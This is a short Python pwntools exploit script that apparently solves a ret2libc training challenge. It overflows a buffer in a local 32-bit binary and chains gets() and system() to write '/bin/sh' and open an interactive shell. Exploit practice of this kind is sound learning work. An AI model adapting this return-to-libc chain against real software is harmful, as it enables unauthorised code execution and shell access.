#!/usr/bin/env python3

from pathlib import Path

from pwn import context, flat, process

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "ret2libc2"

OFFSET = 0x70

GETS_PLT = 0x08048460
SYSTEM_PLT = 0x08048490
POP_EBX_RET = 0x0804843D
BUF2 = 0x0804A080
RET_PLACEHOLDER = 0xDEADBEEF

BANNER = b"What do you think ?"

context.arch = "i386"
context.log_level = "info"


def payload() -> bytes:
    return flat(
        b"A" * OFFSET,
        GETS_PLT, POP_EBX_RET, BUF2,          # gets(buf2)
        SYSTEM_PLT, RET_PLACEHOLDER, BUF2,    # system(buf2)
    )


def main() -> None:
    p = process(str(BIN))
    p.recvuntil(BANNER)
    p.sendline(payload())
    p.sendline(b"/bin/sh")        # 供链上第二次 gets 读取
    p.interactive()


if __name__ == "__main__":
    main()
